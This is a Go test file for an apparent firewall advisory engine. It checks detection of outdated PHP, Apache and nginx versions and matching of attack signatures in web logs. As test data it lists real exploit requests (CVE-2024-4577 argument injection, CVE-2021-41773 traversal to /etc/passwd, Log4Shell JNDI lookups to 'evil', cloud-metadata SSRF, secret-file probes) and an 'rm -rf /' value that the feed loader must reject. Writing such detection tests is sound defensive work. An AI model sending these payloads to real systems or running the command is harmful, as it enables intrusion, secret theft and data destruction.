package advisory

import (
	"testing"

	"github.com/openserverfirewall/osfw/internal/inventory"
)

func TestEoLDetectionAndModernExploitSignatures(t *testing.T) {
	inv := []inventory.Component{
		{Name: "php", Version: inventory.ParseSemver("7.4.33"), Binary: "/usr/local/php74/bin/php"},
		{Name: "php", Version: inventory.ParseSemver("8.3.14"), Binary: "/usr/bin/php8.3"},
		{Name: "apache", Version: inventory.ParseSemver("2.4.49"), Binary: "httpd"},
	}

	eng := NewEngine()
	findings := eng.EvaluateInventory(inv)
	if len(findings) < 2 {
		t.Fatalf("expected EoL/CVE findings for PHP 7.4 and Apache 2.4.49, got %+v", findings)
	}
	if eng.RecommendedMultiplier("php", findings) <= 1.0 {
		t.Fatalf("expected tightened virtual-patch multiplier (>1.0) for host with EoL PHP")
	}

	// Modern 2024-2026 exploit attempts must match accurately (including real-world CVE-2024-4577 %add).
	malicious := []struct {
		svc  string
		line string
		want string
	}{
		{"httpd", "GET /index.php?%add+allow_url_include%3d1 HTTP/1.1", "CVE-2024-4577"},
		{"httpd", "GET /index.php?%ad-d+allow_url_include=1 HTTP/1.1", "CVE-2024-4577"},
		{"httpd", "GET /cgi-bin/.%2e/.%2e/etc/passwd HTTP/1.1", "CVE-2021-41773"},
		{"httpd", "GET /cgi-bin/%%32%65%%32%65%2fetc/passwd HTTP/1.1", "CVE-2021-41773"},
		{"httpd", "GET /.env HTTP/1.1", "SECRET-PROBE"},
		{"httpd", `{"uri":"/.env.local","status":404}`, "SECRET-PROBE"},
		{"httpd", "GET /.git/config HTTP/1.1", "SECRET-PROBE"},
		{"httpd", "GET /.git/HEAD HTTP/1.1", "SECRET-PROBE"},
		{"httpd", "GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1", "PHPUNIT-RCE"},
		{"httpd", "GET /proxy?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1", "CLOUD-SSRF"},
		{"httpd", "POST /xmlrpc.php HTTP/1.1", "WP-XMLRPC"},
		{"httpd", "GET / HTTP/1.1 User-Agent: ${jndi:ldap://evil/a}", "LOG4SHELL"},
		{"httpd", "GET /?x=%24%7bjndi%3aldap%3a%2f%2fevil/a%7d HTTP/1.1", "LOG4SHELL"},
	}
	for _, tc := range malicious {
		hit, ok := eng.MatchLineForService(tc.svc, tc.line)
		if !ok || hit.ID != tc.want {
			t.Fatalf("expected %q on (%s) %q, got (%+v, %v)", tc.want, tc.svc, tc.line, hit, ok)
		}
	}

	// Service scoping: httpd signatures must NOT fire on sshd/mail usernames or subjects!
	if hit, ok := eng.MatchLineForService("sshd", "Failed password for invalid user /.env from 203.0.113.9 port 22"); ok {
		t.Fatalf("httpd signature falsely fired on sshd log: %+v", hit)
	}

	// Invalid Semver{} must NOT trigger bogus PHP-EOL finding.
	if f := eng.EvaluateInventory([]inventory.Component{{Name: "php", Version: inventory.Semver{}, Binary: "/bad"}}); len(f) != 0 {
		t.Fatalf("invalid Semver must be skipped, got %+v", f)
	}
	// Nginx 1.25.1 must trigger CVE-2023-44487 check.
	if f := eng.EvaluateInventory([]inventory.Component{{Name: "nginx", Version: inventory.ParseSemver("1.25.1"), Binary: "nginx"}}); len(f) == 0 {
		t.Fatalf("expected nginx 1.25.1 advisory finding")
	}

	// Benign requests MUST NOT match!
	for _, benign := range []string{
		"GET /about HTTP/1.1 200",
		"GET /index.php?page=2 HTTP/1.1 200",
		"GET /products/env-friendly-bag HTTP/1.1 200",
	} {
		if hit, ok := eng.MatchLine(benign); ok {
			t.Fatalf("benign line %q falsely matched %+v", benign, hit)
		}
	}
}

func TestLoadAdvisoryFeedRejectsUnknownFieldsAndBadRegex(t *testing.T) {
	if _, err := LoadAdvisoryFeedJSON([]byte(`{"schema":"trustwall.advisory.v1","version":1,"exec":"rm -rf /"}`)); err == nil {
		t.Fatalf("expected unknown exec field rejected")
	}
	if _, err := LoadAdvisoryFeedJSON([]byte(`{"schema":"trustwall.advisory.v1","version":1,"signatures":[{"id":"bad","pattern":"[unclosed","severity":30}]}`)); err == nil {
		t.Fatalf("expected invalid RE2 regex rejected")
	}
	if _, err := LoadAdvisoryFeedJSON([]byte(`{"schema":"trustwall.advisory.v1","version":1,"signatures":[{"id":"star","pattern":".*","severity":30}]}`)); err == nil {
		t.Fatalf("expected empty-matching universal regex .* rejected")
	}
	if _, err := LoadAdvisoryFeedJSON([]byte(`{"schema":"trustwall.advisory.v1","version":1,"signatures":[{"id":"neg","pattern":"exploit_xyz","severity":-5}]}`)); err == nil {
		t.Fatalf("expected negative severity rejected")
	}
	if _, err := LoadAdvisoryFeedJSON([]byte(`{"schema":"trustwall.advisory.v1","version":1,"signatures":[{"id":"huge","pattern":"exploit_xyz","severity":500}]}`)); err == nil {
		t.Fatalf("expected out-of-range severity rejected")
	}
	if _, err := LoadAdvisoryFeedJSONWithLimit([]byte(`{"schema":"trustwall.advisory.v1","version":1,"signatures":[{"id":"a","pattern":"foo","severity":10},{"id":"b","pattern":"bar","severity":10}]}`), 1); err == nil {
		t.Fatalf("expected exceeding maxSignatures rejected")
	}
	okJSON := []byte(`{"schema":"trustwall.advisory.v1","version":2,"signatures":[{"id":"custom-cve","pattern":"exploit_xyz","severity":40}]}`)
	feed, err := LoadAdvisoryFeedJSON(okJSON)
	if err != nil || len(feed.Compiled) != 1 {
		t.Fatalf("expected valid advisory feed, got (%+v, %v)", feed, err)
	}
}
